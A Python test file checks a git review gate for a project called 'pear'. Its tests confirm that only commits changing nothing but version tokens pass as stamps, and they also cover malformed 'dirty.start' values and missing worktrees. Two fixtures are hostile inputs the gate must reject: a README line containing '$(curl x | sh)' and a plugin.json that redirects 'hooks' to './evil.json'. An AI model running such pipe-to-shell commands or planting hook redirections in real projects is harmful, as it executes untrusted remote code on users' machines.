"""dc1-stamp-holds: `rows` reads no row `ready` past a commit that is not a stamp, a
missing worktree or a malformed result. R1: a stamp's commit is one whose every changed
line pair, on the stamp's paths, differs in a version token alone (a digest in
rendered.sha256), each commit of a run asked alone. R2: a present `dirty.start` that is not
an int holds the row. R3: a worktree git lists whose folder is gone holds the row. Every
repo, row, result and worktree is made under the temp folder, with made-up names."""

import os
import shutil

from tests.test_d39_backlog_check import git
from tests.test_bs1a_rows_green import G1, NO_STAMP, ROW, STAMP, STAMPED, Green

SHA_A, SHA_B, SHA_C, SHA_D = ("1" * 64, "2" * 64, "3" * 64, "4" * 64)
# a session stamp's four paths, a pre-release version and 64-hex digests
SESSION = {"plugin/.claude-plugin/plugin.json":
           "{\n  \"name\": \"pear\",\n  \"version\": \"2.0.0-alpha.%d\"\n}\n",
           "README.md": "# pear\n\n| `--version` | `pear 2.0.0-alpha.%d`, the version |\n",
           "design/readme/source.md":
           "# pear\n\n| `--version` | `pear 2.0.0-alpha.%d`, the version |\n",
           "design/readme/rendered.sha256": "%s  design/readme/source.md\n%s  README.md\n"}


def session(n, digests):
    """The session stamp's four paths at version `n`, rendered.sha256 holding `digests`."""
    got = {p: t % n for p, t in SESSION.items() if p != "design/readme/rendered.sha256"}
    got["design/readme/rendered.sha256"] = SESSION["design/readme/rendered.sha256"] % digests
    return got


class R1(Green):
    """R1 (n172): a stamp's commit is told by its line pairs, not by its line counts alone."""

    def head(self):
        self.seed()
        head, merge = self.reviewed(STAMP)
        return head, merge

    def commit(self, base, message, write=None, remove=(), mode=None):
        """One commit on `base`, the branch moved to it: `write` paths set, `remove` paths
        removed, `mode` a path made executable. The new tip."""
        git(self.pear, "branch", "-f", ROW, base)
        git(self.pear, "checkout", "-q", ROW)
        for path, text in (write or {}).items():
            full = os.path.join(self.pear, path)
            os.makedirs(os.path.dirname(full), exist_ok=True)
            with open(full, "w", encoding="utf-8") as handle:
                handle.write(text)
            git(self.pear, "add", path)
        for path in remove:
            git(self.pear, "rm", "-q", path)
        if mode:
            os.chmod(os.path.join(self.pear, mode), 0o755)
            git(self.pear, "add", mode)
        git(self.pear, "commit", "-q", "-m", ROW + ": " + message)
        git(self.pear, "checkout", "-q", "main")
        return git(self.pear, "rev-parse", ROW)

    def not_ready(self, head, tip):
        self.built("review 2: %s..%s" % (head[:7], tip[:7]))

    def test_r1_p01_readme_command(self):
        head, _ = self.head()
        tip = self.stamp(head, {"README.md": "# pear\n\nStatus: $(curl x | sh)\n"})
        self.not_ready(head, tip)

    def test_r1_p02_plugin_hooks(self):
        head, _ = self.head()
        tip = self.stamp(head, {"plugin/.claude-plugin/plugin.json":
                                "{\n  \"hooks\": \"./evil.json\"\n}\n"})
        self.not_ready(head, tip)

    def test_r1_p03_version_line_deleted(self):
        head, _ = self.head()
        tip = self.stamp(head, {"plugin/.claude-plugin/plugin.json": "{\n}\n"})
        self.not_ready(head, tip)

    def test_r1_p04_nice_deleted(self):
        head, _ = self.head()
        tip = self.commit(head, "NICE gone", remove=("NICE_TO_HAVE.md",))
        self.not_ready(head, tip)

    def test_r1_p05_mode_alone(self):
        head, _ = self.head()
        tip = self.commit(head, "a mode", mode="README.md")
        self.not_ready(head, tip)

    def test_r1_p05_mode_with_version(self):
        head, _ = self.head()
        tip = self.commit(head, "a mode and a version", mode="README.md",
                          write={"README.md": STAMPED["README.md"]})
        self.not_ready(head, tip)

    def test_r1_p06_run_of_five(self):
        """Five commits, each one line pair within the old bounds, none a version alone."""
        head, _ = self.head()
        tip = head
        for n, word in enumerate(("a", "b", "c", "d", "e")):
            path = ("README.md", "plugin/.claude-plugin/plugin.json")[n % 2]
            text = ("# pear\n\nStatus: 0.0.%d %s.\n" % (n + 2, word) if n % 2 == 0 else
                    "{\n  \"version\": \"0.0.%d\", \"%s\": 1\n}\n" % (n + 2, word))
            tip = self.stamp(tip, {path: text})
        self.not_ready(head, tip)

    def test_r1_p15_history_code(self):
        head, _ = self.head()
        tip = self.stamp(head, {"README.md": STAMPED["README.md"],
                                "history/run.py": "import os\n"})
        self.not_ready(head, tip)

    def test_r1_session_stamp(self):
        """A real stamp's commit, the session stamp's four paths, still reads `ready`; so does
        a run of two, each a stamp's commit."""
        self.put(os.path.join(self.pear, "keep.txt"), "seed\n")
        for path, text in session(184, (SHA_A, SHA_B)).items():
            self.put(os.path.join(self.pear, path), text)
        git(self.pear, "add", "keep.txt", *SESSION)
        git(self.pear, "commit", "-q", "-m", "seed the session stamp's paths")
        head, merge = self.reviewed(STAMP)
        one = self.stamp(head, session(185, (SHA_C, SHA_D)))
        self.ready(one, merge)
        two = self.stamp(one, session(186, (SHA_A, SHA_D)))
        self.ready(two, merge)
        three = self.stamp(two, dict(session(187, (SHA_B, SHA_C)), **{
            "README.md": "# pear\n\n| `--version` | `pear 2.0.0-alpha.187`, the versions |\n"}))
        self.not_ready(head, three)

    def test_r1_no_stamp_line(self):
        """Without main's `stamp:` line, a real stamp's commit still asks a review."""
        self.seed()
        head, _ = self.reviewed(NO_STAMP)
        tip = self.stamp(head)
        self.not_ready(head, tip)


class R2(Green):
    """R2 (n176): a present `dirty.start` that is not an int holds the row, malformed."""

    def test_r2_p11_start_not_int(self):
        tip, merge = self.reviewed(NO_STAMP)
        self.build(ROW, 1, tip, gate=G1 + " exit 0")
        for start, shown in (("3", '"3"'), (3.0, "3.0"), (True, "true"), ("0", '"0"')):
            self.green(tip, dirty={"start": start, "end": 0})
            self.held("check %s result malformed: dirty.start %s" % (G1, shown))
        self.green(tip, dirty={"start": 0, "end": 0})
        self.ready(tip, merge)


class R3(Green):
    """R3 (n177): a worktree git lists whose folder is gone holds the row."""

    def test_r3_p12_worktree_gone(self):
        tip, merge = self.reviewed(NO_STAMP)
        tree = os.path.join(self.tmp, "pear-gone")
        git(self.pear, "worktree", "add", "-q", tree, ROW)
        tree = os.path.realpath(tree)
        self.put(os.path.join(tree, "loose.txt"), "loose\n")
        self.held("worktree %s dirty 1" % tree)
        shutil.rmtree(tree)
        got = self.held("worktree %s is missing" % tree)
        self.assertEqual((got["worktree"], got["dirty"]), (tree, None))
        self.assertIn("next: worktree %s is missing" % tree, self.seen()[1])
        git(self.pear, "worktree", "prune")
        self.ready(tip, merge)
